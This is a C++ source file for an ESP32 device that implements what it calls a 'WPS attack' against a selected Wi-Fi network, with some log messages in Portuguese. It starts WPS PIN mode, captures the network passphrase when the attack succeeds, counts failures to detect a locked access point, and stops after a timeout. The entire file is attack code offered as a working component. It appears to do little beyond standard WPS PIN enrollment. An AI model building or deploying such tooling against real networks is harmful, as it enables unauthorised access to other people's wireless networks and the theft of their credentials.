#include "wps_attack.h"
#include <esp_wps.h>
#include <esp_wifi.h>

static AttackStatus currentStatus;
static bool attackRunning = false;
static unsigned long attackStartTime = 0;
static const unsigned long ATTACK_TIMEOUT = 120000;
static int lockCounter = 0;
static const int LOCK_THRESHOLD = 3;

static void internalWpsCallback(void* arg, esp_event_base_t event_base,
                                int32_t event_id, void* event_data) {
    if (event_base == WIFI_EVENT) {
        switch (event_id) {
            case WIFI_EVENT_STA_WPS_ER_SUCCESS: {
                wifi_event_sta_wps_er_success_t* evt = 
                    (wifi_event_sta_wps_er_success_t*)event_data;
                currentStatus.success = true;
                currentStatus.completed = true;
                currentStatus.password = String((char*)evt->ap_cred[0].passphrase);
                Serial.printf("WPS Success! SSID: %s\n", evt->ap_cred[0].ssid);
                break;
            }

            case WIFI_EVENT_STA_WPS_ER_FAILED: {
                wifi_event_sta_wps_fail_reason_t reason = 
                    *(wifi_event_sta_wps_fail_reason_t*)event_data;
                Serial.printf("WPS Failed. Reason: %d\n", reason);
                lockCounter++;
                if (lockCounter >= LOCK_THRESHOLD) {
                    currentStatus.locked = true;
                }
                currentStatus.success = false;
                currentStatus.completed = true;
                break;
            }

            case WIFI_EVENT_STA_WPS_ER_TIMEOUT:
                Serial.println("WPS Timeout");
                currentStatus.success = false;
                currentStatus.completed = true;
                break;

            case WIFI_EVENT_STA_WPS_ER_PIN: {
                wifi_event_sta_wps_er_pin_t* evt =
                    (wifi_event_sta_wps_er_pin_t*)event_data;
                Serial.printf("WPS PIN: %s\n", evt->pin_code);
                break;
            }
        }
    }
}

void startWPSAttack(const WiFiNetwork& network) {
    currentStatus.completed = false;
    currentStatus.success = false;
    currentStatus.locked = false;
    currentStatus.ssid = network.ssid;
    currentStatus.password = "";
    attackRunning = true;
    attackStartTime = millis();
    lockCounter = 0;

    WiFi.mode(WIFI_MODE_STA);
    WiFi.disconnect();
    delay(100);

    esp_event_handler_register(WIFI_EVENT, ESP_EVENT_ANY_ID, &internalWpsCallback, NULL);

    // Inicializa a struct manualmente
    esp_wps_config_t wps_config;
    memset(&wps_config, 0, sizeof(esp_wps_config_t));
    wps_config.wps_type = WPS_TYPE_PIN;

    esp_wifi_wps_enable(&wps_config);
    esp_wifi_wps_start(0);

    Serial.printf("Iniciando ataque WPS contra %s\n", network.ssid.c_str());
}

AttackStatus checkAttackStatus() {
    if (attackRunning && (millis() - attackStartTime > ATTACK_TIMEOUT)) {
        currentStatus.completed = true;
        currentStatus.success = false;
        attackRunning = false;
        esp_wifi_wps_disable();
    }
    return currentStatus;
}

void stopWPSAttack() {
    attackRunning = false;
    esp_wifi_wps_disable();
    WiFi.disconnect();
}